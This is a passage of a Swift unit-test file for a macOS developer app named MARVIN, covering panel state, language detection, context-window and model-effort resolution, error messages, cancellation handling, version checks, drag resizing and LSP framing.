            BottomPanelMigration.resolve(terminal: false, problems: false, preview: false, graph: false).activeTab,
            equals: .terminal, "default selection"
        )
    }

    runner.test("a stored tab wins over precedence when it is on") {
        let st = BottomPanelMigration.resolve(terminal: true, problems: true, preview: false, graph: false, stored: .problems)
        runner.expect(st.activeTab, equals: .problems, "stored beats precedence")
        // …but not when it is off — that payload is stale.
        runner.expect(
            BottomPanelMigration.resolve(terminal: true, problems: false, preview: false, graph: false, stored: .problems).activeTab,
            equals: .terminal, "stale stored tab ignored"
        )
    }

    runner.test("round-trips through the legacy projection an older build reads") {
        for tab in BottomPanelTab.allCases {
            let p = BottomPanelMigration.project(BottomPanelState(isOpen: true, activeTab: tab))
            let back = BottomPanelMigration.resolve(terminal: p.terminal, problems: p.problems, preview: p.preview, graph: p.graph)
            runner.expect(back.activeTab, equals: tab, "round-trip \(tab.rawValue)")
            runner.expect(back.isOpen, "round-trip open \(tab.rawValue)")
        }
        let closed = BottomPanelMigration.project(BottomPanelState(isOpen: false, activeTab: .terminal))
        runner.expect(!closed.terminal && !closed.problems && !closed.preview && !closed.graph, "closed projects all-false")
    }
}

runner.suite("LanguageDetection") {
    // 2026-08-30 — a Makefile rendered as plain text next to the same file
    // coloured in another IDE. The language WAS recognised; the viewer bailed
    // on `fileExtension.isEmpty` before asking. These pin the by-name set so
    // the detection half can't silently regress.
    func lang(_ name: String) -> String? {
        let ext = (name as NSString).pathExtension
        return LanguageDetection.languageId(forExtension: ext, filename: name)
    }
    runner.test("recognises extensionless files by name") {
        runner.expect(lang("Makefile"), equals: "makefile", "Makefile")
        runner.expect(lang("GNUmakefile"), equals: "makefile", "GNUmakefile")
        runner.expect(lang("Makefile.local"), equals: "makefile", "Makefile.local")
        runner.expect(lang("Dockerfile"), equals: "dockerfile", "Dockerfile")
        runner.expect(lang("Dockerfile.prod"), equals: "dockerfile", "Dockerfile.prod")
        runner.expect(lang(".env"), equals: "bash", ".env")
        runner.expect(lang(".gitignore"), equals: "bash", ".gitignore")
    }
    runner.test("covers the languages this project is actually made of") {
        // The user's project: 2216 .java, 327 .sql, 413 .ts, 61 .yaml.
        runner.expect(lang("Service.java"), equals: "java", "java")
        runner.expect(lang("V1__init.sql"), equals: "sql", "sql")
        runner.expect(lang("app.ts"), equals: "typescript", "ts")
        runner.expect(lang("compose.yaml"), equals: "yaml", "yaml")
        runner.expect(lang("pom.xml"), equals: "xml", "xml")
    }
    runner.test("returns nil for genuinely unknown files, so callers can fall back") {
        runner.expect(lang("photo.heic") == nil, "unknown extension")
        runner.expect(lang("Anexa") == nil, "unknown extensionless name")
    }
}

/// Mirrors `FilesServiceError` / `ChatServiceError` from the MARVIN app
/// target, which `MARVINTests` cannot import (executable targets can't be
/// linked). The SHAPE is what matters: a Swift enum carrying the transport
/// failure as an associated value. Bridging one of these to NSError yields an
/// empty userInfo — which is why the first version of BenignCancellation,
/// written against a hand-built NSError with NSUnderlyingErrorKey, never
/// matched anything the app actually threw.
enum ProbeServiceError: Error {
    case transport(underlying: Error)
    case http(status: Int)
    case badURL
}

/// Accept-and-never-respond TCP listener on an ephemeral port. Makes a request
/// hang so `cancel()` deterministically wins the race — the test then reads a
/// REAL URLSession cancellation instead of asserting against a fixture we
/// invented. That substitution is the bug this suite exists to prevent.
private func withHangingListener(_ body: (UInt16) -> Void) {
    let fd = socket(AF_INET, SOCK_STREAM, 0)
    var yes: Int32 = 1
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &yes, socklen_t(MemoryLayout<Int32>.size))
    var addr = sockaddr_in()
    addr.sin_family = sa_family_t(AF_INET)
    addr.sin_port = 0
    addr.sin_addr.s_addr = inet_addr("127.0.0.1")
    _ = withUnsafePointer(to: &addr) { p in
        p.withMemoryRebound(to: sockaddr.self, capacity: 1) {
            bind(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
        }
    }
    listen(fd, 8)
    var bound = sockaddr_in()
    var len = socklen_t(MemoryLayout<sockaddr_in>.size)
    _ = withUnsafeMutablePointer(to: &bound) { p in
        p.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(fd, $0, &len) }
    }
    let port = UInt16(bigEndian: bound.sin_port)
    DispatchQueue.global().async {
        while true {
            let conn = accept(fd, nil, nil)
            if conn < 0 { return }
            // Held open, never written to.
        }
    }
    body(port)
    close(fd)
}

/// Fire a request at the hanging listener, cancel it, and return the error
/// URLSession actually produced.
private func realCancelledRequestError() -> Error? {
    var captured: Error?
    withHangingListener { port in
        let sem = DispatchSemaphore(value: 0)
        let url = URL(string: "http://127.0.0.1:\(port)/api/files/tree")!
        let task = URLSession.shared.dataTask(with: url) { _, _, err in
            captured = err
            sem.signal()
        }
        task.resume()
        Thread.sleep(forTimeInterval: 0.05)
        task.cancel()
        _ = sem.wait(timeout: .now() + 5)
    }
    return captured
}

runner.suite("AttachmentMentions") {
    runner.test("pulls an image mention out of the surrounding prose") {
        let segs = AttachmentMentions.split("@/Users/x/.marvin/attachments/AB-CD.png\n\nprepare a plan.")
        runner.expect(segs.count, equals: 2, "one image + one text segment")
        runner.expect(segs.first == .image(path: "/Users/x/.marvin/attachments/AB-CD.png"), "image first")
        if case .text(let body) = segs[1] {
            runner.expect(body.contains("prepare a plan."), "prose preserved")
        } else {
            runner.expect(false, "second segment is text")
        }
    }
    runner.test("keeps order across several mentions") {
        let segs = AttachmentMentions.split("before @/a/one.png middle @/b/two.jpg after")
        runner.expect(segs.count, equals: 5, "text/image/text/image/text")
        runner.expect(segs[1] == .image(path: "/a/one.png"), "first image")
        runner.expect(segs[3] == .image(path: "/b/two.jpg"), "second image")
    }
    runner.test("only treats a token-leading @ as a mention") {
        // `foo@/bar.png` is an email-ish string, not an attachment.
        runner.expect(!AttachmentMentions.containsImage("mail me at bob@/x.png"), "mid-token @ ignored")
        runner.expect(AttachmentMentions.containsImage("look @/x.png"), "space-preceded @ matched")
        runner.expect(AttachmentMentions.containsImage("@/x.png"), "start-of-string @ matched")
    }
    runner.test("ignores non-image and relative paths") {
        runner.expect(!AttachmentMentions.containsImage("@/src/main.swift"), "source file is not an image")
        runner.expect(!AttachmentMentions.containsImage("@relative/x.png"), "relative path is not a mention")
        runner.expect(!AttachmentMentions.containsImage("no mentions here"), "plain prose")
    }
    runner.test("is case-insensitive on the extension") {
        runner.expect(AttachmentMentions.containsImage("@/a/SHOT.PNG"), "uppercase extension")
    }
    runner.test("returns the whole string as one text segment when there is nothing to split") {
        let segs = AttachmentMentions.split("just words")
        runner.expect(segs.count, equals: 1, "single segment")
        runner.expect(segs.first == .text("just words"), "unchanged")
    }
}

runner.suite("ContextUsageReader.resolveWindow") {
    runner.test("no view guesses the window by itself") {
        let views = (try? FileManager.default.contentsOfDirectory(at: EngineSource.root.appendingPathComponent("macos/MARVIN"), includingPropertiesForKeys: nil)) ?? []
        let guessing = views.filter { ((try? String(contentsOf: $0, encoding: .utf8)) ?? "").contains("contextWindow(forModelId:") }.map(\.lastPathComponent)
        runner.expect(views.count > 50, "the app's files were read")
        runner.expect(guessing, equals: [], "each asks the one resolver, so the chip and its panel agree")
    }

    // 2026-08-30: the status-bar chip preferred the SDK-reported window and was
    // right; ContextDetailPopover consulted only the server figure and the
    // id-based guess, and rendered "441K / 200K · 100% · start a new session"
    // for a claude-opus-5 session whose every turn reported contextWindow
    // 1000000. 44% used, no errors — the panel was telling the user to discard
    // a healthy session. ADR-0087 landed on one surface and not the other.
    runner.test("the SDK's reported window wins over the server and the id guess") {
        runner.expect(
            ContextUsageReader.resolveWindow(reported: 1_000_000, server: 200_000, modelId: "claude-opus-5") == 1_000_000,
            "reported beats a disagreeing server figure")
    }

    runner.test("without a reported window the server's figure counts, then the id") {
        runner.expect(
            ContextUsageReader.resolveWindow(reported: nil, server: nil, modelId: "vendor/other-model") == 200_000,
            "a model of no known family is taken for 200K")
        runner.expect(
            ContextUsageReader.resolveWindow(reported: nil, server: 1_000_000, modelId: "vendor/other-model") == 1_000_000,
            "server figure beats the id guess when nothing was reported")
    }

    runner.test("the figure is how near the tab is to being summarised, the same everywhere") {
        runner.expect(ContextUsageReader.resolveWindow(engine: 367_000, reported: 1_000_000, server: 1_000_000, modelId: "claude-opus-5"), equals: 367_000, "the engine's word first")
        runner.expect(ContextUsageReader.resolveWindow(engine: nil, reported: 400_000, server: 1_000_000, modelId: nil), equals: 400_000, "without it the tab's own events")
        let start = { (n: String) in Data(#"{"type":"system","subtype":"marvin.context.baseline","maxTokens":400000\#(n)}"#.utf8) }
        let end = { (n: Int) in Data(#"{"type":"result","modelUsage":{"m":{"contextWindow":\#(n)}}}"#.utf8) }
        var window = ContextUsageReader.window(after: nil, cliEventData: start(#","autoCompactThreshold":367000"#))
        runner.expect(window ?? 0, equals: 367_000, "a turn says where it is")
        window = ContextUsageReader.window(after: window, cliEventData: end(1_000_000))
        runner.expect(window ?? 0, equals: 367_000, "the model's window does not hide it")
        runner.expect(ContextUsageReader.window(after: window, cliEventData: Data(#"{"type":"assistant"}"#.utf8)) ?? 0, equals: 367_000, "another event says nothing of it")
        runner.expect(ContextUsageReader.window(after: 367_000, cliEventData: end(200_000)) ?? 0, equals: 200_000, "a smaller model fills sooner")
        runner.expect(ContextUsageReader.window(after: ContextUsageReader.window(after: window, cliEventData: start("")), cliEventData: end(1_000_000)) ?? 0, equals: 1_000_000, "a turn that is not summarised has the model's")
        let load = try? JSONDecoder().decode(SessionContextLoad.self, from: Data(#"{"tokens":140000,"window":367000,"band":"climbing"}"#.utf8))
        runner.expect(load?.text == nil && load?.with(tokens: nil) == load, "as the engine told it")
        runner.expect(load?.with(tokens: 300_000).text ?? "", equals: StatusBarText.context(residentTokens: 300_000, window: 367_000, full: true), "the row of the tab on screen reads as the status bar")
        runner.expect(load?.with(tokens: 300_000).band == .critical, "and is as urgent")
    }

    runner.test("zero and negative windows never win — they fall through") {
        runner.expect(
            ContextUsageReader.resolveWindow(reported: 0, server: 1_000_000, modelId: "claude-opus-5") == 1_000_000,
            "a zero reported window is not a window")
        runner.expect(
            ContextUsageReader.resolveWindow(reported: nil, server: 0, modelId: "claude-opus-4-8[1m]") == 1_000_000,
            "a zero server figure falls through to the marked-id guess")
    }
}

runner.suite("BottomPanelMounting") {
    // The bug this pins (2026-08-30): the bottom panes area stays mounted
    // while the panel is SHUT, so an `onChange(of: activeTab, initial: true)`
    // fired once at launch with the panel closed, mounted nothing, and never
    // fired again — opening the panel does not change the active tab. The
    // Terminal tab opened onto an empty ZStack: no header, no shell, no
    // error. Clicking another tab and back fixed it, which is why it looked
    // intermittent across versions rather than like a bug.
    runner.test("opening the panel mounts the already-selected tab") {
        // Launch: panel closed, terminal remembered as the active tab.
        var mounted = BottomPanelMounting.mounted([], after: BottomPanelState(isOpen: false, activeTab: .terminal))
        runner.expect(mounted.isEmpty, "a closed panel mounts nothing")
        // The user opens it. `activeTab` has NOT changed.
        mounted = BottomPanelMounting.mounted(mounted, after: BottomPanelState(isOpen: true, activeTab: .terminal))
        runner.expect(mounted.contains(.terminal), "opening mounts the selected tab")
    }

    runner.test("switching tabs while open mounts the new one and keeps the old") {
        var mounted = BottomPanelMounting.mounted([], after: BottomPanelState(isOpen: true, activeTab: .terminal))
        mounted = BottomPanelMounting.mounted(mounted, after: BottomPanelState(isOpen: true, activeTab: .graph))
        runner.expect(mounted.contains(.terminal), "terminal stays mounted — scrollback survives a switch")
        runner.expect(mounted.contains(.graph), "graph mounts on activation")
    }

    runner.test("closing never unmounts, and mounts nothing new") {
        var mounted = BottomPanelMounting.mounted([], after: BottomPanelState(isOpen: true, activeTab: .terminal))
        mounted = BottomPanelMounting.mounted(mounted, after: BottomPanelState(isOpen: false, activeTab: .graph))
        runner.expect(mounted == [.terminal], "graph never became visible, so it never mounted")
    }

    runner.test("an unopened tab never mounts — the WKWebView it would cost") {
        let mounted = BottomPanelMounting.mounted([], after: BottomPanelState(isOpen: true, activeTab: .terminal))
        runner.expect(!mounted.contains(.graph), "graph stays unmounted until activated")
    }
}

runner.suite("model-facts") {
    runner.test("a model has the effort levels of its family") {
        for id in ["claude-fable-5-2", "claude-opus-4-7", "claude-opus-5-6", "claude-sonnet-5-6", "claude-haiku-5-5", "anthropic/claude-sonnet-5.6"] {
            runner.expect(ModelFacts.efforts(id), equals: ModelFacts.effortLevels, id)
        }
        runner.expect(ModelFacts.efforts(nil), equals: ModelFacts.effortLevels, "the default model")
        runner.expect(ModelFacts.efforts("claude-opus-4-6"), equals: ["low", "medium", "high", "max"], "no xhigh")
        for id in ["claude-haiku-4-5-20251001", "vendor/other-model"] {
            runner.expect(ModelFacts.efforts(id), equals: ["low", "medium", "high"], id)
        }
    }
    runner.test("the provider's list has the last word on the levels") {
        let listed = ModelFacts.listedEfforts(Data(#"{"models":[{"id":"claude-opus-5-6","efforts":["max","low","ultra"]},{"id":"claude-sonnet-5-6"},{"id":"claude-haiku-5-5","efforts":[]},{"efforts":["low"]},{"id":"vendor/m","efforts":"high"}],"source":"anthropic-api"}"#.utf8)) ?? [:]
        runner.expect(listed.keys.sorted(), equals: ["claude-opus-5-6"], "only a model whose levels were sent")
        runner.expect(ModelFacts.efforts("claude-opus-5-6", listed: listed), equals: ["low", "max"], "its levels, lightest first, without one the app cannot set")
        runner.expect(ModelFacts.efforts("claude-opus-5-6[1m]", listed: listed), equals: ["low", "max"], "the marker is not part of the id")
        runner.expect(ModelFacts.efforts("claude-sonnet-5-6", listed: listed), equals: ModelFacts.effortLevels, "else by the id")
        runner.expect(ModelFacts.efforts(nil, listed: listed), equals: ModelFacts.effortLevels, "the default model")
        let engine = (try? String(contentsOf: EngineSource.root.appendingPathComponent("rust/settings/src/models.rs"), encoding: .utf8)) ?? ""
        runner.expect(engine.contains(#"insert("efforts".into(), facts::efforts(&self.id).into())"#), "the engine sends the list under this name, for every model")
        runner.expect(ModelFacts.listedEfforts(Data("nope".utf8)) == nil && ModelFacts.listedEfforts(Data("{}".utf8)) == nil, "no list: the last one stands")
    }
    runner.test("a level the model lacks runs at the next one below") {
        runner.expect(ModelFacts.effort("xhigh", among: ["low", "medium", "high", "max"]), equals: "high", "xhigh")
        runner.expect(ModelFacts.effort("max", among: ["low", "medium", "high"]), equals: "high", "max")
        runner.expect(ModelFacts.effort("max", among: ModelFacts.effortLevels), equals: "max", "has it")
    }
}

runner.suite("AdvisorTierFloor") {
    runner.test("warns when the second opinion is weaker than the executor") {
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "opus", advisorTier: "sonnet") != nil,
            "opus executor + sonnet advisor"
        )
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "sonnet", advisorTier: "haiku") != nil,
            "sonnet executor + haiku advisor"
        )
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "opus", advisorTier: "haiku") != nil,
            "opus executor + haiku advisor"
        )
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "fable", advisorTier: "opus") != nil,
            "fable executor + opus advisor"
        )
        // The message must name both sides, or it isn't actionable.
        let msg = AdvisorTierFloor.warning(executorTier: "opus", advisorTier: "haiku") ?? ""
        runner.expect(msg.contains("haiku") && msg.contains("opus"), "names both tiers")
    }
    runner.test("stays quiet when the advisor is equal or stronger") {
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "sonnet", advisorTier: "opus") == nil,
            "stronger advisor is the intended shape"
        )
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "opus", advisorTier: "opus") == nil,
            "same tier"
        )
    }
    runner.test("stays quiet when either side is unset or unrankable") {
        // Unset advisor resolves to the latest Opus; unset executor to the
        // runtime default. Neither is a choice made in this dialog.
        runner.expect(AdvisorTierFloor.warning(executorTier: "opus", advisorTier: nil) == nil, "advisor unset")
        runner.expect(AdvisorTierFloor.warning(executorTier: nil, advisorTier: "haiku") == nil, "executor unset")
        // A third-party / OpenRouter model has no position on this scale;
        // guessing one would produce confident nonsense.
        runner.expect(AdvisorTierFloor.warning(executorTier: "opus", advisorTier: "other") == nil, "unrankable advisor")
        runner.expect(AdvisorTierFloor.warning(executorTier: "other", advisorTier: "haiku") == nil, "unrankable executor")
    }
    // OpenRouter's catalogue: `tierFor()` in models.ts derives the tier by
    // substring, so every non-Anthropic id lands in `other` and the tier
    // comparison can say nothing. Price is the only objective signal there —
    // and it is a proxy, so the margin is wide and the wording is honest
    // about what it measures.
    runner.test("falls back to price when the models have no comparable tier") {
        // openai/gpt-5 (executor) vs a cheap open model (advisor).
        let warn = AdvisorTierFloor.warning(
            executorTier: "other", advisorTier: "other",
            executorPrice: 0.00001, advisorPrice: 0.0000002
        )
        runner.expect(warn != nil, "50× cheaper advisor warns")
        runner.expect(warn?.contains("Price isn't capability") ?? false, "says what it measures")
    }
    runner.test("does not nag on a small price gap") {
        runner.expect(
            AdvisorTierFloor.warning(
                executorTier: "other", advisorTier: "other",
                executorPrice: 0.00001, advisorPrice: 0.000008
            ) == nil,
            "within the ratio floor — different pricing, not a weaker model"
        )
    }
    runner.test("price never overrides a tier comparison both sides can answer") {
        // A cheap Opus is still an Opus; tier is exact where it applies.
        runner.expect(
            AdvisorTierFloor.warning(
                executorTier: "sonnet", advisorTier: "opus",
                executorPrice: 0.00001, advisorPrice: 0.0000001
            ) == nil,
            "stronger tier wins over a lower price"
        )
    }
    runner.test("stays quiet when price is missing or zero on either side") {
        runner.expect(
            AdvisorTierFloor.warning(
                executorTier: "other", advisorTier: "other",
                executorPrice: 0.00001, advisorPrice: nil
            ) == nil,
            "no advisor price"
        )
        runner.expect(
            AdvisorTierFloor.warning(
                executorTier: "other", advisorTier: "other",
                executorPrice: 0, advisorPrice: 0
            ) == nil,
            "a free model divides by zero and proves nothing"
        )
    }
    runner.test("compares a tiered executor against an untiered advisor by price") {
        // The realistic OpenRouter mistake: Claude executor, cheap third-party
        // advisor. Neither the tier map nor the old code could see it.
        runner.expect(
            AdvisorTierFloor.warning(
                executorTier: "opus", advisorTier: "other",
                executorPrice: 0.000075, advisorPrice: 0.0000006
            ) != nil,
            "opus executor + cheap untiered advisor"
        )
    }
    runner.test("is case-insensitive on the tier strings") {
        runner.expect(
            AdvisorTierFloor.warning(executorTier: "OPUS", advisorTier: "Haiku") != nil,
            "tiers arrive from JSON; casing is not guaranteed"
        )
    }
}

runner.suite("FilesErrorText") {
    runner.test("shows the route's own sentence, not a code or an enum dump") {
        let body = #"{"error":"path-escapes-cwd","message":"This file is outside the project and cannot be shown: /Users/x/a.png"}"#
        runner.expect(
            FilesErrorText.describe(status: 400, body: body)
                == "This file is outside the project and cannot be shown: /Users/x/a.png",
            "message wins"
        )
    }
    runner.test("an older sidecar sends only a code: map it to a sentence") {
        let t = FilesErrorText.describe(status: 400, body: #"{"error":"path-escapes-cwd"}"#)
        runner.expect(t.contains("outside the project"), "code mapped: \(t)")
        runner.expect(!t.contains("path-escapes-cwd"), "no raw code")
    }
    runner.test("falls back to the status, never to 'error 0'") {
        runner.expect(FilesErrorText.describe(status: 502, body: nil).contains("502"), "status named")
        runner.expect(FilesErrorText.describe(status: 500, body: "<html>").contains("500"), "non-JSON body")
        runner.expect(
            FilesErrorText.describe(status: 400, body: #"{"error":"weird-new-code"}"#).contains("weird-new-code"),
            "unknown code still named"
        )
    }
}

runner.suite("BenignCancellation") {
    runner.test("matches the error a REAL cancelled URLSession request produces") {
        guard let real = realCancelledRequestError() else {
            runner.expect(false, "expected an error from the cancelled request")
            return
        }
        runner.expect(BenignCancellation.matches(real), "raw error from a real cancel")
        // The shape the user actually saw on 2026-08-30: the service wraps
        // that same error in its own enum before it reaches the view.
        runner.expect(
            BenignCancellation.matches(ProbeServiceError.transport(underlying: real)),
            "service enum wrapping a real cancel"
        )
    }
    runner.test("recognises every shape a cancelled request arrives in") {
        runner.expect(BenignCancellation.matches(CancellationError()), "Swift CancellationError")
        runner.expect(BenignCancellation.matches(URLError(.cancelled)), "URLError.cancelled")
        runner.expect(
            BenignCancellation.matches(NSError(domain: NSURLErrorDomain, code: NSURLErrorCancelled)),
            "raw NSURLErrorDomain -999"
        )
        runner.expect(
            BenignCancellation.matches(ProbeServiceError.transport(underlying: URLError(.cancelled))),
            "service enum wrapping URLError.cancelled"
        )
        runner.expect(
            BenignCancellation.matches(
                ProbeServiceError.transport(
                    underlying: NSError(domain: NSURLErrorDomain, code: NSURLErrorCancelled)
                )
            ),
            "service enum wrapping raw -999"
        )
        // Foundation's own nesting still works.
        let wrapped = NSError(
            domain: "MarvinTransport", code: 1,
            userInfo: [NSUnderlyingErrorKey: NSError(domain: NSURLErrorDomain, code: NSURLErrorCancelled)]
        )
        runner.expect(BenignCancellation.matches(wrapped), "wrapped underlying -999")
    }
    runner.test("does NOT swallow real failures") {
        runner.expect(!BenignCancellation.matches(URLError(.timedOut)), "timeout is real")
        runner.expect(!BenignCancellation.matches(URLError(.cannotConnectToHost)), "connect failure is real")
        runner.expect(
            !BenignCancellation.matches(NSError(domain: NSURLErrorDomain, code: NSURLErrorBadServerResponse)),
            "bad response is real"
        )
        // A real failure wrapped in the service enum must stay visible —
        // reflection must not turn the unwrap into a blanket "swallow it".
        runner.expect(
            !BenignCancellation.matches(ProbeServiceError.transport(underlying: URLError(.timedOut))),
            "service enum wrapping timeout is real"
        )
        runner.expect(
            !BenignCancellation.matches(
                ProbeServiceError.transport(underlying: URLError(.cannotConnectToHost))
            ),
            "service enum wrapping connect failure is real"
        )
        runner.expect(!BenignCancellation.matches(ProbeServiceError.http(status: 500)), "http 500 is real")
        runner.expect(!BenignCancellation.matches(ProbeServiceError.badURL), "payload-free case is real")
    }
}

runner.suite("UpdateCheck") {
    runner.test("compares versions numerically, not as strings") {
        // The bug a string compare would cause: "0.1.9" > "0.1.10" lexically,
        // so an update prompt would never fire past x.y.9.
        runner.expect(UpdateCheck.decide(current: "0.1.9", latest: "0.1.10").updateAvailable, "0.1.9 → 0.1.10")
        runner.expect(UpdateCheck.decide(current: "0.1.71", latest: "0.2.0").updateAvailable, "minor bump")
        runner.expect(UpdateCheck.decide(current: "0.9.0", latest: "1.0.0").updateAvailable, "major bump")
        runner.expect(!UpdateCheck.decide(current: "0.1.71", latest: "0.1.71").updateAvailable, "same version")
        runner.expect(!UpdateCheck.decide(current: "0.1.71", latest: "0.1.70").updateAvailable, "never downgrade")
    }
    runner.test("ignores the build suffix the running app carries") {
        // Info.plist holds e.g. "0.1.71+a43b044"; releases are tagged v0.1.71.
        runner.expect(!UpdateCheck.decide(current: "0.1.71+a43b044", latest: "v0.1.71").updateAvailable, "same despite +sha")
        runner.expect(UpdateCheck.decide(current: "0.1.70+abc", latest: "v0.1.71").updateAvailable, "older despite +sha")
    }
    runner.test("a dev build ahead of the newest release is never told to downgrade") {
        runner.expect(!UpdateCheck.decide(current: "0.1.72", latest: "v0.1.71").updateAvailable, "ahead of release")
    }
    runner.test("refuses to decide on an unparseable version") {
        runner.expect(!UpdateCheck.decide(current: "unknown", latest: "v0.1.71").updateAvailable, "bad current")
        runner.expect(!UpdateCheck.decide(current: "0.1.70", latest: "nightly").updateAvailable, "bad latest")
    }
    runner.test("scheduling: never-checked is due, just-checked is not") {
        let now = Date()
        runner.expect(UpdateCheck.isDue(last: nil, now: now), "never checked")
        runner.expect(!UpdateCheck.isDue(last: now.addingTimeInterval(-60), now: now), "checked a minute ago")
        runner.expect(UpdateCheck.isDue(last: now.addingTimeInterval(-25 * 3600), now: now), "checked 25h ago")
    }
    runner.test("skipping a version is per-version, not permanent") {
        let d = UpdateCheck.decide(current: "0.1.70", latest: "v0.1.71")
        runner.expect(!UpdateCheck.shouldPrompt(decision: d, skipped: "0.1.71"), "skipped this one")
        runner.expect(UpdateCheck.shouldPrompt(decision: d, skipped: "0.1.70"), "older skip does not silence")
        runner.expect(UpdateCheck.shouldPrompt(decision: d, skipped: nil), "no skip")
        let same = UpdateCheck.decide(current: "0.1.71", latest: "v0.1.71")
        runner.expect(!UpdateCheck.shouldPrompt(decision: same, skipped: nil), "no update, no prompt")
    }
}

runner.suite("ContextUsage · reported window") {
    func ev(_ j: String) -> Data { Data(j.utf8) }
    runner.test("reads the SDK's own contextWindow from a result event") {
        // The real shape, from a live transcript 2026-08-30.
        let d = ev(#"{"type":"result","modelUsage":{"claude-sonnet-5":{"contextWindow":200000,"maxOutputTokens":32000}}}"#)
        runner.expect(ContextUsageReader.reportedContextWindow(cliEventData: d), equals: 200_000, "200K reported")
    }
    runner.test("takes the largest window when a turn used several models") {
        // Executor + advisor on different models: the bar is about the main
        // conversation's headroom, so the larger window is the right one.
        let d = ev(#"{"type":"result","modelUsage":{"claude-haiku-4-5":{"contextWindow":200000},"claude-opus-5":{"contextWindow":1000000}}}"#)
        runner.expect(ContextUsageReader.reportedContextWindow(cliEventData: d), equals: 1_000_000, "largest wins")
    }
    runner.test("returns nil when there is nothing usable, so the estimate stands") {
        runner.expect(ContextUsageReader.reportedContextWindow(cliEventData: ev(#"{"type":"assistant"}"#)) == nil, "not a result")
        runner.expect(ContextUsageReader.reportedContextWindow(cliEventData: ev(#"{"type":"result"}"#)) == nil, "no modelUsage")
        runner.expect(ContextUsageReader.reportedContextWindow(cliEventData: ev(#"{"type":"result","modelUsage":{"m":{"contextWindow":0}}}"#)) == nil, "zero is not a window")
    }
    runner.test("the id-based estimate covers the 1M marker and the families with a long window") {
        runner.expect(ContextUsageReader.contextWindow(forModelId: "claude-sonnet-4-6[1m]"), equals: 1_000_000, "[1m]")
        for id in ["claude-fable-5-2", "claude-opus-4-7", "claude-opus-5-20260101", "claude-sonnet-5", "claude-haiku-5-5", "anthropic/claude-opus-4.8"] {
            runner.expect(ContextUsageReader.contextWindow(forModelId: id), equals: 1_000_000, id)
        }
        for id in ["claude-sonnet-4-6", "claude-haiku-4-5-20251001", "claude-3-opus-20240229", "vendor/other-model"] {
            runner.expect(ContextUsageReader.contextWindow(forModelId: id), equals: 200_000, id)
        }
    }
}

runner.suite("DragResize") {
    runner.test("dragging UP grows a bottom-anchored pane, dragging DOWN shrinks it") {
        // The bug: the plan grip used `start + translation`, so dragging down
        // grew the pane upward and the handle never tracked the pointer.
        runner.expect(DragResize.height(start: 200, translation: -50, min: 64, max: 520), equals: 250, "up grows")
        runner.expect(DragResize.height(start: 200, translation: 50, min: 64, max: 520), equals: 150, "down shrinks")
        runner.expect(DragResize.height(start: 200, translation: 0, min: 64, max: 520), equals: 200, "no drag, no change")
    }
    runner.test("clamps at both ends without drifting past them") {
        runner.expect(DragResize.height(start: 100, translation: 500, min: 64, max: 520), equals: 64, "clamped to min")
        runner.expect(DragResize.height(start: 100, translation: -900, min: 64, max: 520), equals: 520, "clamped to max")
        // Anchoring on the START height is what keeps a clamped drag reversible:
        // travel far past the min, come back, and the pane follows again.
        runner.expect(DragResize.height(start: 100, translation: -10, min: 64, max: 520), equals: 110, "reversible after clamp")
    }
    runner.test("both of MARVIN's grips use the same bounds they always did") {
        runner.expect(DragResize.height(start: 300, translation: -1000, min: 64, max: 520), equals: 520, "plan max")
        runner.expect(DragResize.height(start: 300, translation: -1000, min: 60, max: 600), equals: 600, "composer max")
    }
}

runner.suite("lsp-framing") {
    func data(_ s: String) -> Data { Data(s.utf8) }
    // Total accessor: a decoder miss must report as a failed expectation,
    // not trap the whole suite on an out-of-range subscript.
    func body(_ msgs: [Data], _ i: Int) -> String {
        i < msgs.count ? String(decoding: msgs[i], as: UTF8.self) : "<missing message \(i) of \(msgs.count)>"
    }

    runner.test("encodes Content-Length in BYTES, not characters") {
        // An em-dash is 3 bytes and 1 Character. Framing by Character
        // count truncates the JSON and desynchronises the stream.
        let body = data(#"{"m":"a — b"}"#)
        runner.expect(body.count, equals: 15, "the body really is longer in bytes than characters")
        var expected = Data("Content-Length: 15\r\n\r\n".utf8)
        expected.append(body)
        runner.expect(LSPMessageFraming.encode(body) == expected, equals: true,
                      "framed bytes match header+body exactly")
    }

    runner.test("decodes one whole message") {
        var d = LSPMessageFraming.Decoder()
        let out = d.feed(LSPMessageFraming.encode(data(#"{"id":1}"#)))
        runner.expect(out.count, equals: 1, "one message")
        runner.expect(body(out, 0), equals: #"{"id":1}"#, "body intact")
        runner.expect(d.pending, equals: 0, "buffer drained")
    }

    runner.test("two messages in ONE read both come out") {
        var d = LSPMessageFraming.Decoder()
        var buf = LSPMessageFraming.encode(data(#"{"id":1}"#))
        buf.append(LSPMessageFraming.encode(data(#"{"id":2}"#)))
        let out = d.feed(buf)
        runner.expect(out.count, equals: 2, "both messages")
        runner.expect(body(out, 1), equals: #"{"id":2}"#, "second body")
    }

    runner.test("a message SPLIT across reads is held, then yielded") {
        var d = LSPMessageFraming.Decoder()
        let framed = LSPMessageFraming.encode(data(#"{"id":7,"x":"yy"}"#))
        // Split mid-header, the case a naive parser gets wrong.
        let first = d.feed(framed.prefix(9))
        runner.expect(first.isEmpty, equals: true, "nothing yet on a partial header")
        let second = d.feed(framed.dropFirst(9))
        runner.expect(second.count, equals: 1, "completes on the second read")
        runner.expect(body(second, 0), equals: #"{"id":7,"x":"yy"}"#, "body intact")
    }

    runner.test("body split byte-by-byte still reassembles") {
        var d = LSPMessageFraming.Decoder()
        let framed = LSPMessageFraming.encode(data(#"{"id":9}"#))
        var got: [Data] = []
        for byte in framed { got += d.feed(Data([byte])) }
        runner.expect(got.count, equals: 1, "exactly one message")
        runner.expect(body(got, 0), equals: #"{"id":9}"#, "body intact")
    }

    runner.test("header keys are case-insensitive and extra headers survive") {
        var d = LSPMessageFraming.Decoder()
        let body = data(#"{"ok":true}"#)
        var buf = Data("Content-Type: application/vscode-jsonrpc\r\ncontent-length: \(body.count)\r\n\r\n".utf8)
        buf.append(body)
        let out = d.feed(buf)
        runner.expect(out.count, equals: 1, "lowercase content-length accepted")
    }

    runner.test("an unreadable header is skipped, not spun on forever") {
        // A desynchronised stream must not wedge the decoder. Feeding
